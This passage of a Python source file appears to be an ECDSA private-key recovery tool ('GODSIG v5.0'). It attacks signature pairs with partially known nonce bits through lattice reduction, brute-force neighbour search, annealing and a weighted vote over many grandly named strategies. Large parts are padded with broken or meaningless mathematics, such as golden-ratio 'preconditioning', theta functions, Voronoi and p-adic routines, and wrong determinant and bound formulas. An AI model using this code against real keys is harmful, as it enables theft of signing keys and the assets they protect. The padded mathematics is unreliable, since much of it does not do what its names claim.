                    s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_k_val,
                    initial_window=N // 1000
                )
                if crissp_result:
                    if solver.verifier.check_key(crissp_result % N, sig=cluster[0], full_k=None):
                        return crissp_result % N
            except Exception:
                pass
        return None

class ExtendedLatticeSolvers:
    @staticmethod
    def build_ntru_style_lattice(s1, s2, z1, z2, r1, r2, N_val, bound, dim):
        M = IntegerMatrix(dim, dim)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return M
        scale = int(bound * 2)
        for i in range(dim):
            M[i, i] = int(N_val * scale)
            if i < dim - 1:
                M[i, (i + 1) % dim] = int(delta_r * scale)
                M[(i + 1) % dim, i] = int(delta_z * scale)
        M[dim - 1, 0] = int(delta_r * scale)
        M[dim - 1, dim - 1] = int(bound)
        return M

    @staticmethod
    def build_tensor_lattice(s1, s2, z1, z2, r1, r2, N_val, bound, dim):
        half_dim = dim // 2
        M1 = IntegerMatrix(half_dim, half_dim)
        M2 = IntegerMatrix(half_dim, half_dim)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return IntegerMatrix(dim, dim)
        scale = int(bound * 2)
        for i in range(half_dim):
            M1[i, i] = int(N_val * scale)
            if i > 0:
                M1[i, 0] = int(delta_r * scale)
        for i in range(half_dim):
            M2[i, i] = int(bound)
            if i > 0:
                M2[i, 0] = int(delta_z * scale)
        M = IntegerMatrix(dim, dim)
        for i in range(half_dim):
            for j in range(half_dim):
                for k in range(half_dim):
                    for l in range(half_dim):
                        row = i * half_dim + k
                        col = j * half_dim + l
                        if row < dim and col < dim:
                            M[row, col] = int(M1[i, j] * M2[k, l])
        return M

    @staticmethod
    def solve_with_module_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** (unknown_bits // 2)
        for dim in [8, 16, 24, 32, 48, 64]:
            try:
                M = ExtendedLatticeSolvers.build_ntru_style_lattice(
                    s1, s2, z1, z2, r1, r2, N_val, bound, dim
                )
                for block in [min(20, dim), min(40, dim), min(60, dim)]:
                    BKZ.reduction(M, BKZ.Param(block_size=max(2, block), max_loops=10))
                for i in range(min(dim, 10)):
                    for j in range(min(dim, 5)):
                        d_cand = int(M[i, j]) % N_val
                        if verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                            return d_cand
                        d_cand_neg = (-int(M[i, j])) % N_val
                        if verifier.check_key(d_cand_neg, sig=cluster[0], full_k=None):
                            return d_cand_neg
            except Exception:
                continue
        return None

class ExtendedSearchEngine:
    @staticmethod
    def exhaustive_neighbor_search(verifier, d_candidate, cluster, max_range=1000000, step_schedule=None):
        if step_schedule is None:
            step_schedule = [1, 2, 4, 8, 16, 32, 64, 128, 256, 512, 1024, 2048, 4096, 8192, 16384, 32768, 65536]
        for step in step_schedule:
            if step > max_range:
                break
            for offset in range(step, max_range + 1, step):
                d_plus = (d_candidate + offset) % N
                d_minus = (d_candidate - offset) % N
                if verifier.check_key(d_plus, sig=cluster[0], full_k=None):
                    return d_plus
                if verifier.check_key(d_minus, sig=cluster[0], full_k=None):
                    return d_minus
                if offset <= 100000:
                    for fine in range(1, step):
                        d_fine_plus = (d_candidate + offset - fine) % N
                        d_fine_minus = (d_candidate - offset + fine) % N
                        if verifier.check_key(d_fine_plus, sig=cluster[0], full_k=None):
                            return d_fine_plus
                        if verifier.check_key(d_fine_minus, sig=cluster[0], full_k=None):
                            return d_fine_minus
        return None

    @staticmethod
    def parallel_gradient_descent(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster,
                                   num_workers=8, iterations_per_worker=100000):
        import random, math, time
        from multiprocessing import Pool
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_center = (delta_z * inv_delta_r) % N_val
        def gradient_worker(args):
            worker_id, seed, center, N_val, s1, s2, z1, z2, r1, r2, mask, known_val = args
            random.seed(seed + worker_id)
            best_d = center
            best_fitness = float('inf')
            inv_s1 = pow(s1, -1, N_val)
            inv_s2 = pow(s2, -1, N_val)
            for i in range(iterations_per_worker):
                temperature = 1.0 - (i / iterations_per_worker)
                radius = int(N_val * temperature / 100)
                offset = int(random.gauss(0, max(1, radius)))
                d_test = (center + offset) % N_val
                k1 = (z1 * inv_s1 + d_test * r1 * inv_s1) % N_val
                k2 = (z2 * inv_s2 + d_test * r2 * inv_s2) % N_val
                fitness = bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
                if fitness < best_fitness:
                    best_fitness = fitness
                    best_d = d_test
                    if fitness == 0:
                        return best_d
                    center = best_d
            return best_d if best_fitness < 20 else None
        args_list = [
            (i, int(time.time()), d_center, N_val, s1, s2, z1, z2, r1, r2, mask, known_val)
            for i in range(num_workers)
        ]
        try:
            with ThreadPoolExecutor(max_workers=num_workers) as executor:
                results = list(executor.map(gradient_worker, args_list))
        except Exception:
            results = []
            for args in args_list:
                try:
                    results.append(gradient_worker(args))
                except Exception:
                    results.append(None)
        for d_candidate in results:
            if d_candidate is not None:
                if verifier.check_key(d_candidate, sig=cluster[0], full_k=None):
                    return d_candidate
                result = ExtendedSearchEngine.exhaustive_neighbor_search(
                    verifier, d_candidate, cluster, max_range=100000
                )
                if result:
                    return result
        return None

class StrategyFusionEngine:
    @staticmethod
    def weighted_strategy_fusion(solver, cluster, mask, known_k_val, strategies_results):
        from collections import Counter
        all_candidates = []
        for strategy_name, result in strategies_results.items():
            if result is not None:
                weight = StrategyFusionEngine.strategy_weight(strategy_name)
                for _ in range(weight):
                    all_candidates.append(result)
        if not all_candidates:
            return None
        vote_counts = Counter(all_candidates)
        most_common = vote_counts.most_common(10)
        for candidate, count in most_common:
            if solver.verifier.check_key(candidate, sig=cluster[0], full_k=None):
                return candidate
            for offset in range(1, 10000):
                if solver.verifier.check_key((candidate + offset) % N, sig=cluster[0], full_k=None):
                    return (candidate + offset) % N
                if solver.verifier.check_key((candidate - offset) % N, sig=cluster[0], full_k=None):
                    return (candidate - offset) % N
        return None

    @staticmethod
    def strategy_weight(strategy_name):
        weights = {
            'solve_two_signatures_unified': 1,
            'solve_two_signatures_specialized': 2,
            'solve_two_signatures_hybrid': 2,
            'solve_two_signatures_hybrid_manual': 3,
            'solve_two_signatures_5x5_kannan': 3,
            'solve_two_signatures_hybrid_ULTRA': 4,
            'solve_two_signatures_MEGA_FOUR': 4,
            'solve_two_signatures_MEGA_HYBRID_sns': 5,
            'solve_two_signatures_MEGA_HYBRID_ULTRA': 5,
            'solve_two_signatures_MEGA_HYBRID_ULTRA_suii': 6,
            'solve_two_signatures_MEGA_HYBRID_ULTRA_666': 6,
            'solve_two_signatures_MEGA_HYBRID_ULTRA_opip': 7,
            'solve_two_signatures_OMEGA_SIGNATURE_APOCALYPSE': 8,
        }
        return weights.get(strategy_name, 1)

    @staticmethod
    def ensemble_solve(solver, cluster, mask, known_k_val):
        import time
        strategies = [
            'solve_two_signatures_unified',
            'solve_two_signatures_specialized',
            'solve_two_signatures_hybrid',
            'solve_two_signatures_MEGA_FOUR',
            'solve_two_signatures_MEGA_HYBRID_ULTRA',
            'solve_two_signatures_OMEGA_SIGNATURE_APOCALYPSE',
        ]
        results = {}
        start_time = time.time()
        for strategy_name in strategies:
            if time.time() - start_time > 600:
                break
            if hasattr(solver, strategy_name):
                try:
                    strategy = getattr(solver, strategy_name)
                    result = strategy(cluster, mask, known_k_val)
                    if result:
                        results[strategy_name] = result
                        if solver.verifier.check_key(result, sig=cluster[0], full_k=None):
                            return result
                except Exception:
                    continue
        if results:
            return StrategyFusionEngine.weighted_strategy_fusion(
                solver, cluster, mask, known_k_val, results
            )
        return None

# =====================================================================
# ULTRA ADVANCED MATHEMATICAL ENHANCEMENTS - GODSIG v5.0
# =====================================================================

class LatticePreconditioner:
    @staticmethod
    def balanced_reduction(M):
        n = M.nrows
        changed = True
        iterations = 0
        max_iter = 2 * n
        while changed and iterations < max_iter:
            changed = False
            iterations += 1
            for i in range(n):
                row_norm_sq = sum(int(M[i, j])**2 for j in range(M.ncols))
                for j in range(i + 1, n):
                    other_norm_sq = sum(int(M[j, k])**2 for k in range(M.ncols))
                    if other_norm_sq == 0:
                        continue
                    mu = round(sum(int(M[i, k]) * int(M[j, k]) for k in range(M.ncols)) / other_norm_sq)
                    if mu != 0:
                        for k in range(M.ncols):
                            M[i, k] = int(M[i, k]) - mu * int(M[j, k])
                        changed = True
        return M

    @staticmethod
    def size_reduction(M, eta=0.51):
        n = M.nrows
        G = GSO.Mat(M); G.update_gso()
        for i in range(n):
            for j in range(i - 1, -1, -1):
                mu_ij = G.get_mu(i, j)
                if abs(mu_ij) > eta:
                    q = round(mu_ij)
                    for k in range(M.ncols):
                        M[i, k] = int(M[i, k]) - q * int(M[j, k])
                    G = GSO.Mat(M); G.update_gso()
        return M

    @staticmethod
    def deep_insertion_lll(M, delta=0.99, max_depth=None):
        if max_depth is None:
            max_depth = M.nrows
        n = M.nrows
        G = GSO.Mat(M); G.update_gso()
        k = 1
        while k < n:
            for j in range(k - 1, -1, -1):
                mu_kj = G.get_mu(k, j)
                if abs(mu_kj) > 0.5:
                    q = round(mu_kj)
                    for col in range(M.ncols):
                        M[k, col] = int(M[k, col]) - q * int(M[j, col])
                    G = GSO.Mat(M); G.update_gso()
            best_pos = k
            best_score = G.get_r(k, k)
            for i in range(k - 1, max(0, k - max_depth), -1):
                sum_mu = 0
                for j in range(i):
                    mu_kj = G.get_mu(k, j)
                    sum_mu += mu_kj * mu_kj * G.get_r(j, j)
                r_new = G.get_r(k, k) + sum_mu
                if r_new < best_score * delta:
                    best_pos = i
                    best_score = r_new
            if best_pos < k:
                row_k = [int(M[k, col]) for col in range(M.ncols)]
                for idx in range(k, best_pos, -1):
                    for col in range(M.ncols):
                        M[idx, col] = int(M[idx - 1, col])
                for col in range(M.ncols):
                    M[best_pos, col] = row_k[col]
                G = GSO.Mat(M); G.update_gso()
                k = max(best_pos, 1)
            else:
                if k > 0:
                    r_k = G.get_r(k, k)
                    r_km1 = G.get_r(k - 1, k - 1)
                    mu = G.get_mu(k, k - 1)
                    if r_k < (delta - mu * mu) * r_km1:
                        for col in range(M.ncols):
                            tmp = int(M[k, col])
                            M[k, col] = int(M[k - 1, col])
                            M[k - 1, col] = tmp
                        G = GSO.Mat(M); G.update_gso()
                        k = max(k - 1, 1)
                        continue
                k += 1
        return M

    @staticmethod
    def seysen_reduction(M):
        n = M.nrows
        max_iter = 3 * n
        for iteration in range(max_iter):
            improved = False
            for i in range(n):
                for j in range(n):
                    if i == j:
                        continue
                    row_i = [int(M[i, col]) for col in range(M.ncols)]
                    row_j = [int(M[j, col]) for col in range(M.ncols)]
                    norm_i_sq = sum(x * x for x in row_i)
                    norm_j_sq = sum(x * x for x in row_j)
                    if norm_j_sq == 0:
                        continue
                    dot = sum(a * b for a, b in zip(row_i, row_j))
                    q = round(dot / norm_j_sq)
                    if q != 0:
                        for col in range(M.ncols):
                            M[i, col] = int(M[i, col]) - q * int(M[j, col])
                        improved = True
            if not improved:
                break
        return M

    @staticmethod
    def partial_hkz_reduction(M, k=4):
        n = M.nrows
        for start in range(0, n - k + 1):
            sub_M = IntegerMatrix(k, M.ncols)
            for i in range(k):
                for j in range(M.ncols):
                    sub_M[i, j] = int(M[start + i, j])
            BKZ.reduction(sub_M, BKZ.Param(block_size=k, max_loops=50))
            for i in range(k):
                for j in range(M.ncols):
                    M[start + i, j] = int(sub_M[i, j])
        return M

    @staticmethod
    def trlift_preconditioning(M):
        n = M.nrows
        phi = (1 + 5 ** 0.5) / 2
        psi = 1.839286
        for i in range(n):
            scale_factor = int(psi ** (i + 1))
            for j in range(M.ncols):
                if int(M[i, j]) != 0:
                    M[i, j] = int(M[i, j]) * scale_factor // int(phi ** (i % 3 + 1))
        return M

    @staticmethod
    def full_precondition(M, dim, bound):
        M = LatticePreconditioner.balanced_reduction(M)
        M = LatticePreconditioner.size_reduction(M)
        if dim <= 64:
            M = LatticePreconditioner.seysen_reduction(M)
        M = LatticePreconditioner.trlift_preconditioning(M)
        if dim <= 50:
            hkz_k = min(4, dim)
            M = LatticePreconditioner.partial_hkz_reduction(M, k=hkz_k)
        M = LatticePreconditioner.deep_insertion_lll(M)
        return M

class DiophantineEngine:
    @staticmethod
    def dirichlet_approximation(alpha_list, Q):
        n = len(alpha_list)
        dim = n + 1
        M = IntegerMatrix(dim, dim)
        M[0, 0] = 1
        for i in range(n):
            M[0, i + 1] = int(alpha_list[i] * Q)
        for i in range(n):
            M[i + 1, i + 1] = Q
        LLL.reduction(M)
        q = int(M[0, 0])
        if q == 0:
            q = 1
        approximations = []
        for i in range(n):
            p_i = int(M[0, i + 1])
            approximations.append((q, p_i, abs(q * alpha_list[i] - p_i)))
        return approximations

    @staticmethod
    def khinchin_constant():
        import math
        return (math.pi ** 2) / (12 * math.log(2))

    @staticmethod
    def continued_fraction_expansion(x, max_terms=50):
        terms = []
        current = float(x)
        for _ in range(max_terms):
            a_i = int(current)
            terms.append(a_i)
            frac = current - a_i
            if frac < 1e-15:
                break
            current = 1.0 / frac
        return terms

    @staticmethod
    def convergents_from_cf(terms):
        if not terms:
            return []
        convergents = []
        p_prev2, p_prev1 = 0, 1
        q_prev2, q_prev1 = 1, 0
        for a_k in terms:
            p_k = a_k * p_prev1 + p_prev2
            q_k = a_k * q_prev1 + q_prev2
            if q_k != 0:
                convergents.append((p_k, q_k, p_k / q_k))
            p_prev2, p_prev1 = p_prev1, p_k
            q_prev2, q_prev1 = q_prev1, q_k
        return convergents

    @staticmethod
    def best_rational_approximation(x, max_denominator):
        if max_denominator <= 0:
            return (int(x), 1)
        low_n, low_d = 0, 1
        high_n, high_d = 1, 0
        best_n, best_d = int(x), 1
        best_error = abs(x - best_n / best_d)
        mediant_n = low_n + high_n
        mediant_d = low_d + high_d
        iterations = 0
        max_iter = 1000
        while mediant_d <= max_denominator and iterations < max_iter:
            iterations += 1
            mediant_val = mediant_n / mediant_d
            error = abs(x - mediant_val)
            if error < best_error:
                best_error = error
                best_n, best_d = mediant_n, mediant_d
            if mediant_val < x:
                low_n, low_d = mediant_n, mediant_d
            else:
                high_n, high_d = mediant_n, mediant_d
            mediant_n = low_n + high_n
            mediant_d = low_d + high_d
        return (best_n, best_d)

    @staticmethod
    def apply_to_ecdsa_hnp(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        target_ratio = (-delta_z * pow(delta_r, -1, N_val)) % N_val
        normalized = target_ratio / N_val
        cf_terms = DiophantineEngine.continued_fraction_expansion(normalized, max_terms=100)
        convergents = DiophantineEngine.convergents_from_cf(cf_terms)
        candidates = []
        for p, q, approx in convergents:
            if q > 0 and q < N_val:
                if math.gcd(q, N_val) == 1:
                    d_cand = (p * pow(q, -1, N_val)) % N_val
                else:
                    d_cand = (p * N_val // q) % N_val
                if d_cand > 0 and d_cand < N_val:
                    candidates.append(d_cand)
        return candidates

class GeometryOfNumbersEngine:
    @staticmethod
    def minkowski_first_theorem(dim, det_L):
        import math
        return math.sqrt(dim) * (det_L ** (1.0 / dim))

    @staticmethod
    def minkowski_second_theorem(dim, det_L):
        import math
        gamma_n = (2 / math.pi) * math.gamma(dim / 2 + 1) ** (2.0 / dim)
        return math.sqrt(gamma_n) * (det_L ** (1.0 / dim))

    @staticmethod
    def hermite_constant_estimate(dim):
        import math
        if dim <= 0:
            return 1.0
        return (dim / (2 * math.pi * math.e)) * (math.pi * dim) ** (1.0 / dim)

    @staticmethod
    def successive_minima_estimate(dim, det_L, k):
        import math
        gamma_n = GeometryOfNumbersEngine.hermite_constant_estimate(dim)
        return math.sqrt(gamma_n) * (dim / max(k, 1)) * (det_L ** (1.0 / dim))

    @staticmethod
    def covering_radius_estimate(dim, det_L):
        import math
        gamma_n = GeometryOfNumbersEngine.hermite_constant_estimate(dim)
        return (math.sqrt(dim) / 2) * math.sqrt(gamma_n) * (det_L ** (1.0 / dim))

    @staticmethod
    def flatness_theorem_bound(dim, det_L, K=None):
        import math
        gamma_dim = GeometryOfNumbersEngine.hermite_constant_estimate(dim)
        lambda_1 = GeometryOfNumbersEngine.minkowski_first_theorem(dim, det_L)
        return dim * gamma_dim / lambda_1 if lambda_1 > 0 else float('inf')

    @staticmethod
    def rogers_bound(dim):
        import math
        zeta_n = sum(1 / (k ** dim) for k in range(1, 100))
        gamma_n = GeometryOfNumbersEngine.hermite_constant_estimate(dim)
        return (zeta_n * math.gamma(dim + 1) / (2 ** dim)) * (1 / math.sqrt(gamma_n)) ** dim

    @staticmethod
    def mahler_measure_estimate(basis_vectors):
        import math
        measure = 1.0
        for vec in basis_vectors:
            norm = math.sqrt(sum(x * x for x in vec))
            measure *= max(1.0, norm)
        return measure ** (1.0 / len(basis_vectors)) if basis_vectors else 1.0

    @staticmethod
    def siegel_mean_value(dim):
        import math
        gamma_term = math.gamma(dim / 2 + 1) ** (1.0 / dim)
        return gamma_term / math.sqrt(math.pi)

    @staticmethod
    def transference_theorem_bound(dim, det_L, p=2):
        import math
        C = 2 / math.pi if p == 2 else 1
        return C * dim / GeometryOfNumbersEngine.minkowski_first_theorem(dim, det_L)

    @staticmethod
    def compute_lattice_determinant(M):
        import math
        n = M.nrows
        m = M.ncols
        G = [[0] * m for _ in range(m)]
        for i in range(m):
            for j in range(m):
                for k in range(n):
                    G[i][j] += int(M[k, i]) * int(M[k, j])
        det = 1.0
        for i in range(m):
            det *= G[i][i]
        return math.sqrt(abs(det))

class VoronoiAnalyzer:
    @staticmethod
    def compute_voronoi_relevant_vectors(M):
        n = M.nrows
        relevant = []
        for i in range(n):
            for j in range(i + 1, n):
                v_i = [int(M[i, k]) for k in range(M.ncols)]
                v_j = [int(M[j, k]) for k in range(M.ncols)]
                for sign1 in [1, -1]:
                    for sign2 in [1, -1]:
                        vec = [sign1 * v_i[k] + sign2 * v_j[k] for k in range(len(v_i))]
                        if any(x != 0 for x in vec):
                            relevant.append(tuple(vec))
        return list(set(relevant))

    @staticmethod
    def voronoi_cell_volume(M, det_L=None):
        if det_L is not None:
            return det_L
        return GeometryOfNumbersEngine.compute_lattice_determinant(M)

    @staticmethod
    def covering_radius_from_voronoi(M):
        relevant = VoronoiAnalyzer.compute_voronoi_relevant_vectors(M)
        max_dist_sq = 0
        for vec in relevant:
            dist_sq = sum(x * x for x in vec) / 4
            if dist_sq > max_dist_sq:
                max_dist_sq = dist_sq
        import math
        return math.sqrt(max_dist_sq)

    @staticmethod
    def is_perfect_form(M):
        n = M.nrows
        expected_minima = n * (n + 1) // 2
        min_norm_sq = float('inf')
        min_vectors = []
        for i in range(n):
            vec = [int(M[i, j]) for j in range(M.ncols)]
            norm_sq = sum(x * x for x in vec)
            if norm_sq < min_norm_sq and norm_sq > 0:
                min_norm_sq = norm_sq
                min_vectors = [vec]
            elif norm_sq == min_norm_sq:
                min_vectors.append(vec)
        all_min = []
        for v in min_vectors:
            all_min.append(tuple(v))
            all_min.append(tuple(-x for x in v))
        return len(set(all_min)) >= expected_minima

    @staticmethod
    def ryshkov_polyhedron_point(M):
        n = M.nrows
        point = []
        for i in range(n):
            for j in range(i, n):
                vec_i = [int(M[i, k]) for k in range(M.ncols)]
                vec_j = [int(M[j, k]) for k in range(M.ncols)]
                dot = sum(a * b for a, b in zip(vec_i, vec_j))
                point.append(dot)
        return point

    @staticmethod
    def delaunay_triangulation_quality(M):
        import math
        n = M.nrows
        if n < 3:
            return 0.0
        angles = []
        for i in range(n):
            for j in range(i + 1, n):
                vec_i = [int(M[i, k]) for k in range(M.ncols)]
                vec_j = [int(M[j, k]) for k in range(M.ncols)]
                dot = sum(a * b for a, b in zip(vec_i, vec_j))
                norm_i = sum(a * a for a in vec_i) ** 0.5
                norm_j = sum(a * a for a in vec_j) ** 0.5
                if norm_i > 0 and norm_j > 0:
                    cos_angle = dot / (norm_i * norm_j)
                    cos_angle = max(-1, min(1, cos_angle))
                    angles.append(math.acos(cos_angle))
        if not angles:
            return 0.0
        return min(angles) / max(angles) if max(angles) > 0 else 0.0

class FourierLatticeEngine:
    @staticmethod
    def theta_function_lattice(M, tau=1j, max_terms=100):
        import cmath
        n = M.nrows
        result = 0
        for i in range(min(n, max_terms)):
            vec = [int(M[i, j]) for j in range(M.ncols)]
            norm_sq = sum(x * x for x in vec)
            result += cmath.exp(cmath.pi * 1j * tau * norm_sq)
        return result

    @staticmethod
    def jacobi_theta_2(q, max_terms=50):
        result = 0
        for n in range(max_terms):
            exponent = (n + 0.5) ** 2
            result += 2 * (q ** exponent)
        return result

    @staticmethod
    def jacobi_theta_3(q, max_terms=50):
        result = 1
        for n in range(1, max_terms):
            result += 2 * (q ** (n * n))
        return result

    @staticmethod
    def jacobi_theta_4(q, max_terms=50):
        result = 1
        for n in range(1, max_terms):
            result += 2 * ((-1) ** n) * (q ** (n * n))
        return result

    @staticmethod
    def poisson_summation_check(M, test_point):
        det_L = GeometryOfNumbersEngine.compute_lattice_determinant(M)
        theta_val = FourierLatticeEngine.theta_function_lattice(M, tau=1j)
        if abs(theta_val) > 0 and det_L > 0:
            return abs(theta_val) * det_L
        return 0

    @staticmethod
    def gaussian_mass_lattice(M, sigma=1.0, max_samples=1000):
        import math
        n = M.nrows
        mass = 0.0
        for i in range(min(n, max_samples)):
            vec = [int(M[i, j]) for j in range(M.ncols)]
            norm_sq = sum(x * x for x in vec)
            mass += math.exp(-math.pi * norm_sq / (sigma ** 2))
        return mass

    @staticmethod
    def smoothing_parameter_estimate(M, epsilon=0.01):
        import math
        det_L = GeometryOfNumbersEngine.compute_lattice_determinant(M)
        n = M.nrows
        return math.sqrt(math.log(2 * n * (1 + 1.0 / epsilon)) / math.pi) / (det_L ** (1.0 / n))

    @staticmethod
    def dual_lattice_fourier_coefficient(M, freq_vector):
        det_L = GeometryOfNumbersEngine.compute_lattice_determinant(M)
        n = M.nrows
        dot_product = sum(int(M[0, j]) * freq_vector[j] for j in range(len(freq_vector)))
        import cmath
        return cmath.exp(-2 * cmath.pi * 1j * dot_product) / det_L

class BKZAutotuneEngine:
    @staticmethod
    def optimal_block_size(dim, root_hermite_target=None):
        import math
        if root_hermite_target is None:
            root_hermite_target = 1.01
        if root_hermite_target <= 1:
            return dim
        ln_target = math.log(root_hermite_target)
        beta = int(dim / (2 * math.e * math.pi * (ln_target ** 2)))
        return max(2, min(beta, dim, 120))

    @staticmethod
    def predicted_loops(dim, block_size):
        import math
        return int(dim * math.log(max(dim, 2)) / max(block_size, 1))

    @staticmethod
    def progressive_bkz_schedule(dim, min_block=10, max_block=None):
        if max_block is None:
            max_block = min(dim, 120)
        schedule = []
        current = min_block
        while current <= max_block:
            loops = BKZAutotuneEngine.predicted_loops(dim, current)
            schedule.append((current, min(loops, 100)))
            if current < 30:
                current += 5
            elif current < 60:
                current += 10
            else:
                current += 15
        return schedule

    @staticmethod
    def autotune_bkz(M, dim, target_quality=None):
        import math
        det_L = GeometryOfNumbersEngine.compute_lattice_determinant(M)
        gh = GeometryOfNumbersEngine.minkowski_first_theorem(dim, det_L)
        if target_quality is None:
            target_quality = gh * 1.1
        block = BKZAutotuneEngine.optimal_block_size(dim)
        schedule = BKZAutotuneEngine.progressive_bkz_schedule(dim, max_block=block)
        for block_size, loops in schedule:
            try:
                par = BKZ.Param(block_size=block_size, max_loops=loops, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                BKZ.reduction(M, par)
                current_gh = GeometryOfNumbersEngine.compute_lattice_determinant(M)
                if current_gh <= target_quality:
                    break
            except Exception:
                continue
        return M

    @staticmethod
    def pump_and_jump_bkz(M, dim, pump_k=3):
        block_schedule = BKZAutotuneEngine.progressive_bkz_schedule(dim)
        for block_size, _ in block_schedule:
            for _ in range(pump_k):
                try:
                    par = BKZ.Param(block_size=block_size, max_loops=3, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                    BKZ.reduction(M, par)
                except Exception:
                    break
            jump_block = min(block_size + 20, dim, 120)
            try:
                par = BKZ.Param(block_size=jump_block, max_loops=2, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                BKZ.reduction(M, par)
            except Exception:
                pass
        return M

    @staticmethod
    def self_dual_bkz(M, dim, iterations=3):
        for _ in range(iterations):
            try:
                par = BKZ.Param(block_size=min(dim // 2, 60), max_loops=5, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT)
                BKZ.reduction(M, par)
            except Exception:
                pass
            try:
                LLL.reduction(M)
            except Exception:
                pass
        return M

class AdvancedEnumerationEngine:
    @staticmethod
    def cylinder_pruning_enumeration(M, target_norm, dim, pruning_prob=0.5):
        import math, random
        G = GSO.Mat(M); G.update_gso()
        r_diagonal = [G.get_r(i, i) for i in range(dim)]
        sorted_indices = sorted(range(dim), key=lambda i: r_diagonal[i])
        candidates = []
        def recursive_enum(level, coeffs, current_norm, max_level=dim):
            if level == max_level:
                if current_norm <= target_norm:
                    candidates.append(tuple(coeffs))
                return
            idx = sorted_indices[level]
            bound_at_level = target_norm * (1 - level / max_level)
            if random.random() > pruning_prob:
                return
            max_coeff = int(math.sqrt(bound_at_level / (r_diagonal[idx] + 1))) + 3
            max_coeff = min(max_coeff, 30)
            for c in range(-max_coeff, max_coeff + 1):
                new_norm = current_norm + c * c * r_diagonal[idx]
                if new_norm <= bound_at_level:
                    recursive_enum(level + 1, coeffs + [c], new_norm, max_level)
        recursive_enum(0, [], 0)
        return candidates

    @staticmethod
    def kannan_pruning_enumeration(M, target_norm, dim):
        import math
        G = GSO.Mat(M); G.update_gso()
        r_diagonal = [G.get_r(i, i) for i in range(dim)]
        mu_matrix = [[G.get_mu(i, j) for j in range(dim)] for i in range(dim)]
        candidates = []
        def kannan_enum(k, c_k, u, bound):
            if k == 0:
                norm_sq = 0
                for i in range(dim):
                    coeff_sum = u[i]
                    for j in range(i):
                        coeff_sum += u[j] * mu_matrix[j][i]
                    norm_sq += coeff_sum * coeff_sum * r_diagonal[i]
                if norm_sq <= target_norm * target_norm:
                    candidates.append(tuple(u))
                return
            center = c_k[k - 1]
            max_u = int(math.sqrt(bound / r_diagonal[k - 1])) + 1
            for u_k in range(int(center) - max_u, int(center) + max_u + 1):
                u[k - 1] = u_k
                new_c = list(c_k)
                for i in range(k - 1):
                    new_c[i] = c_k[i] - (u_k - center) * mu_matrix[k - 1][i]
                new_bound = bound - (u_k - center) ** 2 * r_diagonal[k - 1]
                if new_bound >= 0:
                    kannan_enum(k - 1, new_c, u, new_bound)
        initial_c = [0] * dim
        initial_u = [0] * dim
        kannan_enum(dim, initial_c, initial_u, target_norm * target_norm)
        return candidates

    @staticmethod
    def randomized_enumeration(M, dim, num_samples=1000, radius_factor=1.5):
        import random, math
        G = GSO.Mat(M); G.update_gso()
        det_L = 1
        for i in range(dim):
            det_L *= G.get_r(i, i)
        det_L = det_L ** 0.5
        gh = GeometryOfNumbersEngine.minkowski_first_theorem(dim, det_L)
        radius = radius_factor * gh
        candidates = []
        for _ in range(num_samples):
            coeffs = [random.gauss(0, radius / math.sqrt(dim)) for _ in range(dim)]
            rounded = [round(c) for c in coeffs]
            vec = [0] * M.ncols
            for i in range(dim):
                for j in range(M.ncols):
                    vec[j] += rounded[i] * int(M[i, j])
            norm_sq = sum(v * v for v in vec)
            if norm_sq <= radius * radius:
                candidates.append(tuple(rounded))
        return candidates

class pAdicLatticeEngine:
    @staticmethod
    def padic_valuation(n, p):
        if n == 0:
            return float('inf')
        count = 0
        while n % p == 0:
            n //= p
            count += 1
        return count

    @staticmethod
    def padic_norm(n, p):
        if n == 0:
            return 0
        return p ** (-pAdicLatticeEngine.padic_valuation(n, p))

    @staticmethod
    def padic_lll(M, p, dim):
        LLL.reduction(M)
        for i in range(dim):
            for j in range(M.ncols):
                val = int(M[i, j])
                v_p = pAdicLatticeEngine.padic_valuation(val, p)
                if v_p > 2:
                    reduced = val // (p ** (v_p - 1))
                    M[i, j] = reduced
        LLL.reduction(M)
        return M

    @staticmethod
    def hensel_lift_lattice(M, p, target_precision):
        M_mod_p = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_mod_p[i, j] = int(M[i, j]) % p
        LLL.reduction(M_mod_p)
        current_precision = 1
        M_lifted = IntegerMatrix(M.nrows, M.ncols)
        for i in range(M.nrows):
            for j in range(M.ncols):
                M_lifted[i, j] = int(M_mod_p[i, j])
        while current_precision < target_precision:
            next_precision = min(current_precision * 2, target_precision)
            for i in range(M.nrows):
                for j in range(M.ncols):
                    val = int(M_lifted[i, j])
                    correction = (int(M[i, j]) - val) % (p ** next_precision)
                    M_lifted[i, j] = val + correction
            current_precision = next_precision
        return M_lifted

    @staticmethod
    def ultrametric_orthogonalization(M, dim):
        rows_with_norm = []
        for i in range(dim):
            row = [int(M[i, j]) for j in range(M.ncols)]
            ultrametric_norm = max(abs(x) for x in row) if row else 0
            rows_with_norm.append((ultrametric_norm, row))
        rows_with_norm.sort(key=lambda x: x[0], reverse=True)
        for i, (norm, row) in enumerate(rows_with_norm):
            for j, val in enumerate(row):
                M[i, j] = val
        return M

class RandomizedLatticeSearch:
    @staticmethod
    def simulated_annealing_search(M, dim, target_norm, max_iterations=100000):
        import random, math
        current_coeffs = [random.randint(-10, 10) for _ in range(dim)]
        def compute_norm(coeffs):
            vec = [0] * M.ncols
            for i in range(dim):
